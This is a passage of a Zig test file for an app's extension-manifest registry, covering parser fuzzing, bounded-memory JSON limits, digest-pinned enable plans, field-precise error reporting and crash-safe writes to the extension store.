/// `limits.manifest_bytes`, and a read that needs more fails the test.
const read_memory = 64 * manifest.limits.manifest_bytes;

const Fuzz = struct {
    input: []u8,
    memory: []u8,
};

fn fuzzManifest(f: *const Fuzz, smith: *testing.Smith) anyerror!void {
    const bytes = f.input[0..smith.sliceWithHash(f.input, 0x4578)];
    var fixed: std.heap.FixedBufferAllocator = .init(f.memory);
    var diag: manifest.Diagnostic = .{};
    var m = manifest.parseAndValidate(fixed.allocator(), bytes, &diag) catch |err| switch (err) {
        error.OutOfMemory => return error.UnboundedMemory,
        else => {
            // A refusal says where in a path no longer than its buffer.
            try testing.expect(diag.len <= diag.buf.len);
            return;
        },
    };
    defer m.deinit();
    // What is read whole reads again from its own bytes to the same manifest, and is shown.
    try testing.expectEqualSlices(u8, bytes, m.source);
    try testing.expect(!m.grants().needs_computer);
    for (m.read) |h| try testing.expect(manifest.validHost(h));
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try m.grants().writeText(&out.writer);
    try m.grants().writeJson(&out.writer);
}

test "fuzz: any bytes read as a manifest, without a crash and in bounded memory" {
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes + 1);
    defer gpa.free(input);
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    var corpus: std.ArrayList([]const u8) = .empty;
    defer {
        for (corpus.items) |e| gpa.free(e);
        corpus.deinit(gpa);
    }
    var sources: [registry.shipped.len + 4][]const u8 = undefined;
    for (registry.shipped, 0..) |s, i| sources[i] = s.bytes;
    sources[registry.shipped.len] = acme;
    sources[registry.shipped.len + 1] = "{\"v\":1,\"v\":1}";
    sources[registry.shipped.len + 2] = "[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[";
    sources[registry.shipped.len + 3] = "{\"panels\":[{\"id\":\"p\",\"title\":\"t\",\"x\":{\"y\":[[[[[[[[[[1]]]]]]]]]]}}]}";
    for (sources) |src| {
        const e = try gpa.alloc(u8, 4 + src.len);
        std.mem.writeInt(u32, e[0..4], @intCast(src.len), .little);
        @memcpy(e[4..], src);
        try corpus.append(gpa, e);
    }
    const f: Fuzz = .{ .input = input, .memory = memory };
    try testing.fuzz(&f, fuzzManifest, .{ .corpus = corpus.items });
}

test "the deepest and the widest JSON a manifest's size allows are read in bounded memory" {
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes);
    defer gpa.free(input);
    // As deep as the size allows: refused before any tree is built.
    @memset(input[0 .. input.len / 2], '[');
    @memset(input[input.len / 2 ..], ']');
    var fixed: std.heap.FixedBufferAllocator = .init(memory);
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input, null));
    // As many values as the size allows: refused the same way.
    input[0] = '[';
    var i: usize = 1;
    while (i + 3 < input.len) : (i += 2) {
        input[i] = '0';
        input[i + 1] = ',';
    }
    input[i] = '0';
    input[i + 1] = ']';
    fixed.reset();
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input[0 .. i + 2], null));
    // Values up to the limit are read, and the tree fits in the memory a read may take.
    fixed.reset();
    // `[0,0,...,0]` with as many values as the limit: `[` and `,` count one each.
    const end = 2 * manifest.limits.values;
    input[end] = ']';
    try testing.expectError(error.WrongType, manifest.parseAndValidate(fixed.allocator(), input[0 .. end + 1], null));
}

/// An allocator that writes over what it frees, so that a read of freed memory reads garbage
/// and fails the test, rather than reading what was there.
const Poisoning = struct {
    child: std.mem.Allocator,

    fn allocator(self: *Poisoning) std.mem.Allocator {
        return .{ .ptr = self, .vtable = &.{ .alloc = alloc, .resize = resize, .remap = remap, .free = free } };
    }

    fn alloc(ctx: *anyopaque, len: usize, alignment: std.mem.Alignment, ret: usize) ?[*]u8 {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        return self.child.rawAlloc(len, alignment, ret);
    }

    fn resize(ctx: *anyopaque, buf: []u8, alignment: std.mem.Alignment, new_len: usize, ret: usize) bool {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        return self.child.rawResize(buf, alignment, new_len, ret);
    }

    fn remap(_: *anyopaque, _: []u8, _: std.mem.Alignment, _: usize, _: usize) ?[*]u8 {
        return null;
    }

    fn free(ctx: *anyopaque, buf: []u8, alignment: std.mem.Alignment, ret: usize) void {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        @memset(buf, 0xaa);
        self.child.rawFree(buf, alignment, ret);
    }
};

test "a plan and a policy outlive the extension they came from" {
    var poisoning: Poisoning = .{ .child = gpa };
    var reg = Registry.init(poisoning.allocator());
    defer reg.deinit();
    _ = try reg.importManifest(acme, null);
    const shown = (try reg.inspect("acme")).digest;
    var plan = try reg.planEnable(gpa, "acme", shown, .{});
    var plan_live = true;
    defer if (plan_live) plan.deinit();
    // The extension is removed while its plan is still shown: every part of the plan is read
    // after, from the plan's own memory.
    try reg.remove("acme");
    try testing.expectEqualStrings("acme", plan.id);
    try expectStrings(&.{ "api.acme.dev", "cdn.acme.dev" }, plan.hosts_to_allow);
    try expectStrings(&.{"api.acme.dev"}, plan.hosts_to_read);
    try testing.expectEqual(@as(usize, 3), plan.rules_to_add.len);
    try testing.expectEqualStrings("hold-acme-delete", plan.rules_to_add[0].id);
    try testing.expectEqualStrings("api.acme.dev", plan.rules_to_add[0].host);
    try testing.expectEqualStrings("tool_declared", plan.rules_to_add[0].fact);
    try testing.expectEqualStrings("delete_", plan.rules_to_add[0].match.versioned_prefix);
    try testing.expectEqualStrings("Allow a delete call on api.acme.dev?", plan.rules_to_add[0].ask.?);
    var after = try plan.applyTo(gpa, .{});
    defer after.deinit();
    // The policy outlives the plan too.
    plan.deinit();
    plan_live = false;
    try expectStrings(&.{ "api.acme.dev", "cdn.acme.dev" }, after.policy.hosts);
    try testing.expectEqualStrings("acme", after.policy.rules[0].extension);
    try testing.expectEqualStrings("hold-acme-delete", after.policy.rules[0].rule);
}

/// `acme` with one rule's action changed: the same id, another rule.
fn acmeWith(from: []const u8, to: []const u8) ![]u8 {
    const out = try std.mem.replaceOwned(u8, gpa, acme, from, to);
    try testing.expect(!std.mem.eql(u8, out, acme));
    return out;
}

test "a digest shown is the digest enabled, and a changed rule of one id is a new rule" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    _ = try reg.importManifest(acme, null);

    // The digest is read from the grants as the command line and the app get them, as JSON.
    const json = try jsonOf(try reg.inspect("acme"));
    defer gpa.free(json);
    const parsed = try std.json.parseFromSlice(std.json.Value, gpa, json, .{});
    defer parsed.deinit();
    const shown = manifest.parseDigest(parsed.value.object.get("digest").?.string).?;
    var v1_plan = try reg.planEnable(gpa, "acme", shown, .{});
    defer v1_plan.deinit();
    var v1 = try v1_plan.applyTo(gpa, .{});
    defer v1.deinit();

    // acme v2 replaces v1 between the inspection and the click: what was shown is not enabled.
    const v2_bytes = try acmeWith("\"action\":\"hold\",\"ask\":\"Allow a delete call on api.acme.dev?\"", "\"action\":\"allow\"");
    defer gpa.free(v2_bytes);
    try reg.remove("acme");
    _ = try reg.importManifest(v2_bytes, null);
    try testing.expectError(error.ChangedSinceShown, reg.planEnable(gpa, "acme", shown, v1.policy));

    // Shown again, v2 is planned against the computer with v1: its `hold-acme-delete` is
    // another rule, which replaces v1's, and taking a hold away grants.
    const v2_shown = (try reg.inspect("acme")).digest;
    var plan = try reg.planEnable(gpa, "acme", v2_shown, v1.policy);
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 1), plan.rules_to_add.len);
    try testing.expectEqualStrings("hold-acme-delete", plan.rules_to_add[0].id);
    try testing.expectEqual(manifest.Action.allow, plan.rules_to_add[0].action);
    try testing.expectEqual(@as(usize, 1), plan.rules_replaced.len);
    try testing.expectEqual(manifest.Action.hold, plan.rules_replaced[0].action);
    try testing.expect(!plan.grantsNothing());
    var v2 = try plan.applyTo(gpa, v1.policy);
    defer v2.deinit();
    try testing.expectEqual(@as(usize, 3), v2.policy.rules.len);
    for (v2.policy.rules) |r| {
        if (std.mem.eql(u8, r.rule, "hold-acme-delete")) try testing.expectEqual(manifest.Action.allow, r.action);
    }
}

test "an extension that only holds and denies grants nothing" {
    const restrict =
        \\{"v":1,"kind":"declarative","id":"guard","name":"Guard","presets":{"hosts":["api.acme.dev"]},
        \\ "rules":[{"id":"deny-admin","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"equals":"admin"}},"action":"deny"},
        \\  {"id":"hold-delete","when":{"host":"api.acme.dev","fact":"tool_declared"},"action":"hold","ask":"Allow it?"}]}
    ;
    var reg = Registry.init(gpa);
    defer reg.deinit();
    _ = try reg.importManifest(restrict, null);
    const policy: registry.Policy = .{ .hosts = &.{"api.acme.dev"} };
    var plan = try reg.planEnable(gpa, "guard", (try reg.inspect("guard")).digest, policy);
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 2), plan.rules_to_add.len);
    try testing.expect(plan.grantsNothing());

    // Contrast: the same extension with an allow grants.
    const granting = try std.mem.replaceOwned(u8, gpa, restrict, "\"action\":\"deny\"", "\"action\":\"allow\"");
    defer gpa.free(granting);
    const renamed = try std.mem.replaceOwned(u8, gpa, granting, "\"id\":\"guard\"", "\"id\":\"guard2\"");
    defer gpa.free(renamed);
    _ = try reg.importManifest(renamed, null);
    var allows = try reg.planEnable(gpa, "guard2", (try reg.inspect("guard2")).digest, policy);
    defer allows.deinit();
    try testing.expect(!allows.grantsNothing());
}

test "a refusal names its place, with every index" {
    const cases = [_]struct { from: []const u8, to: []const u8, at: []const u8 }{
        .{ .from = "{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}", .to = "{\"host\":\"other.acme.io\",\"fact\":\"tool_declared\"}", .at = "rules[2].when.host" },
        .{ .from = "\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .to = "\"kind\":{\"equals\"", .at = "rules[1].when.fact" },
        .{ .from = "\"template\":\"acme-key\",", .to = "", .at = "presets.secrets[0].template" },
        .{ .from = "\"header:x-acme-key\"", .to = "\"header:x-acme-key\",\"body\"", .at = "presets.secrets[0].places[1]" },
        .{ .from = "\"ACME_API_KEY\"", .to = "\"PATH\"", .at = "presets.secrets[0].env_var" },
        .{ .from = "{\"id\":\"acme-summary\",", .to = "{", .at = "panels[1].id" },
        .{ .from = "\"tools\":[]", .to = "\"tools\":[7]", .at = "tools[0]" },
        .{ .from = "\"read\":[", .to = "\"reads\":[", .at = "presets.reads" },
        .{ .from = "{\"equals\":\"admin\"}", .to = "{\"equals\":7}", .at = "rules[1].when.kind.equals" },
        .{ .from = "{\"versioned_prefix\":\"delete_\"}", .to = "{\"versioned_prefix\":\"\"}", .at = "rules[0].when.kind.versioned_prefix" },
        .{ .from = "\"action\":\"deny\"", .to = "\"action\":null", .at = "rules[1].action" },
        // A key named twice is named by its whole path.
        .{ .from = "\"hosts\":[\"api.acme.dev\",", .to = "\"hosts\":[],\"hosts\":[\"api.acme.dev\",", .at = "presets.hosts" },
        .{ .from = "{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .to = "{\"host\":\"api.acme.dev\",\"host\":\"x\",\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .at = "rules[1].when.host" },
        .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"summary\"},{\"kind\":\"a\",\"kind\":\"b\"}]", .at = "panels[1].widgets[1].kind" },
        // Of a key named twice inside the value of another, the inner one is met first.
        .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"tools\":{\"a\":1,\"a\":2}", .at = "tools.a" },
        // A key that is not plain printable ASCII is named byte for byte, so none is left out.
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":\"traffic\",\"\\u00e9\":{\"\\u00e9\":1,\"\xc3\xa9\":2}", .at = "panels[1].\\xc3\\xa9.\\xc3\\xa9" },
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":{\"\":1,\"\":2}", .at = "panels[1].where.\"\"" },
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":{\"a.b[0]\\\\ c\":1,\"a.b[0]\\\\ c\":2}", .at = "panels[1].where.a\\x2eb\\x5b0\\x5d\\x5c\\x20c" },
        .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"\\u00e9\":1", .at = "\\xc3\\xa9" },
    };
    for (cases) |case| {
        const bad = try acmeWith(case.from, case.to);
        defer gpa.free(bad);
        var diag: manifest.Diagnostic = .{};
        if (manifest.parseAndValidate(gpa, bad, &diag)) |m| {
            var kept = m;
            kept.deinit();
            return error.TestUnexpectedResult;
        } else |_| {}
        try testing.expectEqualStrings(case.at, diag.field());
    }
}

test "a manifest is read from its own copy of the bytes" {
    const buf = try gpa.dupe(u8, acme);
    defer gpa.free(buf);
    var m = try manifest.parseAndValidate(gpa, buf, null);
    defer m.deinit();
    @memset(buf, 'x');
    try testing.expectEqualStrings(acme, m.source);
    var digest: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(acme, &digest, .{});
    try testing.expectEqualSlices(u8, &digest, &m.digest);
    try testing.expectEqualStrings("api.acme.dev", m.hosts[0]);
}

test "an id Ravine ships is never read from the store, whether or not the shipped ones are" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    const shadow = try std.mem.replaceOwned(u8, gpa, acme, "\"id\":\"acme\"", "\"id\":\"anthropic\"");
    defer gpa.free(shadow);
    try tmp.dir.writeFile(io, .{ .sub_path = "anthropic.json", .data = shadow });
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try testing.expectError(error.ShippedWithRavine, reg.loadStore());
    try testing.expectError(error.ShippedWithRavine, reg.importManifest(shadow, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
}

fn failingSync(_: registry.Store) registry.StoreError!void {
    return error.InputOutput;
}

test "a directory that cannot be synced leaves the store and the registry in agreement" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    // Import: the rename is done when the directory's sync fails. The import is refused, so
    // the file is taken back, and a registry read from the store again finds nothing.
    {
        var reg = Registry.init(gpa);
        defer reg.deinit();
        reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = failingSync };
        try testing.expectError(error.InputOutput, reg.importManifest(acme, null));
        try testing.expectEqual(@as(usize, 0), reg.list().len);
        var fresh = Registry.init(gpa);
        defer fresh.deinit();
        fresh.store = .{ .io = io, .dir = tmp.dir };
        try fresh.loadStore();
        try testing.expectEqual(@as(usize, 0), fresh.list().len);
    }

    // Remove: the file is gone when the directory's sync fails, so the registry no longer
    // holds the extension either, and the failure is still said.
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    _ = try reg.importManifest(acme, null);
    reg.store.?.sync_dir = failingSync;
    try testing.expectError(error.RemovedWithoutSync, reg.remove("acme"));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    try testing.expectError(error.FileNotFound, tmp.dir.access(io, "acme.json", .{}));
}

/// Fails the directory's sync after making the directory read-only, so the import's file can
/// be neither synced into it nor taken back out.
fn lockingSync(s: registry.Store) registry.StoreError!void {
    s.dir.setPermissions(s.io, .fromMode(0o555)) catch return error.AccessDenied;
    return error.InputOutput;
}

test "an import that can be neither synced nor taken back is held, as the store holds it" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = lockingSync };
    const failed = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.ImportedWithoutSync, failed);
    try testing.expectEqual(@as(usize, 1), reg.list().len);

    var fresh = Registry.init(gpa);
    defer fresh.deinit();
    fresh.store = .{ .io = io, .dir = tmp.dir };
    try fresh.loadStore();
    try testing.expectEqual(@as(usize, 1), fresh.list().len);
    try testing.expectEqualStrings(&manifest.digestHex(reg.list()[0].manifest.digest), &manifest.digestHex(fresh.list()[0].manifest.digest));
}

test "a file of the store the registry does not hold is never written over" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.writeFile(io, .{ .sub_path = "acme.json", .data = "kept" });

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("kept", try tmp.dir.readFile(io, "acme.json", &buf));
    try expectOnly(tmp.dir, "acme.json");
}

test "a link of the store's name, even one to nothing, is never written over" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.symLink(io, "nowhere/acme.json", "acme.json", .{});

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [64]u8 = undefined;
    const n = try tmp.dir.readLink(io, "acme.json", &buf);
    try testing.expectEqualStrings("nowhere/acme.json", buf[0..n]);
    try expectOnly(tmp.dir, "acme.json");
}

/// The store holds `name` and nothing else: a refused import leaves no file of its own.
fn expectOnly(dir: std.Io.Dir, name: []const u8) !void {
    var it = dir.iterate();
    var count: usize = 0;
    while (try it.next(testing.io)) |item| {
        try testing.expectEqualStrings(name, item.name);
        count += 1;
    }
    try testing.expectEqual(@as(usize, 1), count);
}

test "a manifest in another encoding than UTF-8 is not JSON, whatever it holds" {
    // UTF-16, little-endian with its byte order mark, of a manifest that also names a key
    // twice and writes its version as 1.0.
    const inner = try acmeWith("{\"v\":1,", "{\"v\":1.0,\"v\":1,");
    defer gpa.free(inner);
    const wide = try gpa.alloc(u8, 2 + 2 * inner.len);
    defer gpa.free(wide);
    wide[0] = 0xff;
    wide[1] = 0xfe;
    for (inner, 0..) |c, i| {
        wide[2 + 2 * i] = c;
        wide[3 + 2 * i] = 0;
    }
    try testing.expectError(error.NotJson, manifest.parseAndValidate(gpa, wide, null));
    for ([_][]const u8{ "\xfe\xff", "\xff\xfe\x00\x00", "\x00\x00\xfe\xff", "\xef\xbb\xbf" }) |mark| {
        const marked = try std.mem.concat(gpa, u8, &.{ mark, acme });
        defer gpa.free(marked);
        try testing.expectError(error.NotJson, manifest.parseAndValidate(gpa, marked, null));
    }
}

test "a panel's layout is any JSON within its depth, its keys told apart by their bytes" {
    const kept = [_][]const u8{
        // The same letter composed and decomposed: two keys, not one named twice.
        "[{\"kind\":\"summary\",\"\\u00e9\":1,\"e\\u0301\":2}]",
        "[{\"kind\":\"summary\",\"\xc3\xa9\":1,\"e\xcc\x81\":2}]",
        // A number too large for a float, and a null, are JSON a layout may hold.
        "[[[[[[1e9999]]]]]]",
        "[{\"kind\":null,\"at\":-0.5e+3,\"on\":true}]",
    };
    for (kept) |layout| {
        const bytes = try acmeWith("[{\"kind\":\"summary\"}]", layout);
        defer gpa.free(bytes);
        var m = try manifest.parseAndValidate(gpa, bytes, null);
        m.deinit();
    }
}

const fixed_nonce: [8]u8 = @splat(0);
const fixed_tmp = "acme.0000000000000000.json.tmp";

/// Another writer takes the import's temporary name once the import has published under its
/// own, then the directory's sync fails.
fn takenTmpThenFailingSync(s: registry.Store) registry.StoreError!void {
    try s.dir.writeFile(s.io, .{ .sub_path = fixed_tmp, .data = "other" });
    return error.InputOutput;
}

test "a refused import removes only its own files, never one that took its name since" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = takenTmpThenFailingSync, .nonce = fixed_nonce };
    try testing.expectError(error.InputOutput, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("other", try tmp.dir.readFile(io, fixed_tmp, &buf));
    try expectOnly(tmp.dir, fixed_tmp);
}

test "a store that cannot be written to refuses an id it holds as already imported" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.writeFile(io, .{ .sub_path = "acme.json", .data = "kept" });
    try tmp.dir.setPermissions(io, .fromMode(0o555));

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    const refused_import = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.AlreadyImported, refused_import);
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("kept", try tmp.dir.readFile(io, "acme.json", &buf));
    try expectOnly(tmp.dir, "acme.json");

    // A store that cannot be written to and holds no file of the id says so.
    try tmp.dir.deleteFile(io, "acme.json");
    try tmp.dir.setPermissions(io, .fromMode(0o555));
    const denied = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.AccessDenied, denied);
}

// ---------------------------------------------------------------------------------------------
// The corpus the app reads too
// ---------------------------------------------------------------------------------------------

/// The cases the engine and the app must read alike; `app/Tests/RavineAppTests/
/// ExtensionPresetsTests.swift` reads the same file.
const parity_corpus = @embedFile("parity_corpus.json");

fn hexBytes(a: std.mem.Allocator, hex: []const u8) ![]u8 {
    const out = try a.alloc(u8, hex.len / 2);
    _ = try std.fmt.hexToBytes(out, hex);
    return out;
}

/// The bytes of a case: its manifest, changed as the case says.
fn caseBytes(a: std.mem.Allocator, base: []const u8, case: std.json.ObjectMap) ![]const u8 {
    var bytes: []const u8 = base;
    if (case.get("shipped")) |id| {
        bytes = for (registry.shipped) |s| {
            if (std.mem.eql(u8, s.id, id.string)) break s.bytes;
        } else return error.TestUnexpectedResult;
    }
    if (case.get("from")) |from| {
        const to = if (case.get("to_hex")) |h| try hexBytes(a, h.string) else case.get("to").?.string;
        const changed = try std.mem.replaceOwned(u8, a, bytes, from.string, to);
        // Every case changes the manifest it starts from.
        try testing.expect(!std.mem.eql(u8, changed, bytes));
        bytes = changed;
    }
    if (case.get("prefix_hex")) |h| bytes = try std.mem.concat(a, u8, &.{ try hexBytes(a, h.string), bytes });
    if (case.get("utf16")) |order| {
        const wide = try a.alloc(u8, 2 + 2 * bytes.len);
        const little = std.mem.eql(u8, order.string, "le");
        wide[0..2].* = if (little) .{ 0xff, 0xfe } else .{ 0xfe, 0xff };
        for (bytes, 0..) |c, i| {
            try testing.expect(c < 0x80);
            wide[2 + 2 * i ..][0..2].* = if (little) .{ c, 0 } else .{ 0, c };
        }
        bytes = wide;
    }
    return bytes;
}

/// The app's name for a reason: the engine's error, its first letter in lower case.
fn sameReason(err: anyerror, reason: []const u8) bool {
    const name = @errorName(err);
    return name.len == reason.len and std.ascii.toLower(name[0]) == reason[0] and std.mem.eql(u8, name[1..], reason[1..]);
}

fn expectNames(want: std.json.Value, got: []const []const u8) !void {
    try testing.expectEqual(want.array.items.len, got.len);
    for (want.array.items, got) |w, g| try testing.expectEqualStrings(w.string, g);
}

test "every case of the parity corpus is read as the app reads it" {
    var arena: std.heap.ArenaAllocator = .init(gpa);
    defer arena.deinit();
    const a = arena.allocator();
    const corpus = try std.json.parseFromSliceLeaky(std.json.Value, a, parity_corpus, .{});
    const base = corpus.object.get("base").?.string;
    const cases = corpus.object.get("cases").?.array.items;
    try testing.expect(cases.len >= 100);
    for (cases) |c| {
        const case = c.object;
        const name = case.get("name").?.string;
        errdefer std.debug.print("parity corpus: {s}\n", .{name});
        const bytes = try caseBytes(a, base, case);
        var diag: manifest.Diagnostic = .{};
        if (case.get("refused")) |reason| {
            const at = if (case.get("at")) |x| x.string else "";
            if (manifest.parseAndValidate(gpa, bytes, &diag)) |m_ok| {
                var m = m_ok;
                m.deinit();
                return error.TestExpectedError;
            } else |err| {
                if (!sameReason(err, reason.string)) {
                    std.debug.print("refused for {t}, not {s}\n", .{ err, reason.string });
                    return error.TestUnexpectedResult;
                }
                try testing.expectEqualStrings(at, diag.field());
            }
        } else {
            const want = case.get("accepted").?.object;
            var m = try manifest.parseAndValidate(gpa, bytes, &diag);
            defer m.deinit();
            if (want.get("decoders")) |d| try expectNames(d, m.decoders);
            if (want.get("panels")) |p| {
                try testing.expectEqual(p.array.items.len, m.panels.len);
                for (p.array.items, m.panels) |w, g| try testing.expectEqualStrings(w.string, g.name());
            }
            if (want.get("rules")) |r| {
                try testing.expectEqual(r.array.items.len, m.rules.len);
                for (r.array.items, m.rules) |w, g| try testing.expectEqualStrings(w.string, g.id);
            }
            if (want.get("digest")) |d| try testing.expectEqualStrings(d.string, &manifest.digestHex(m.digest));
        }
    }
}
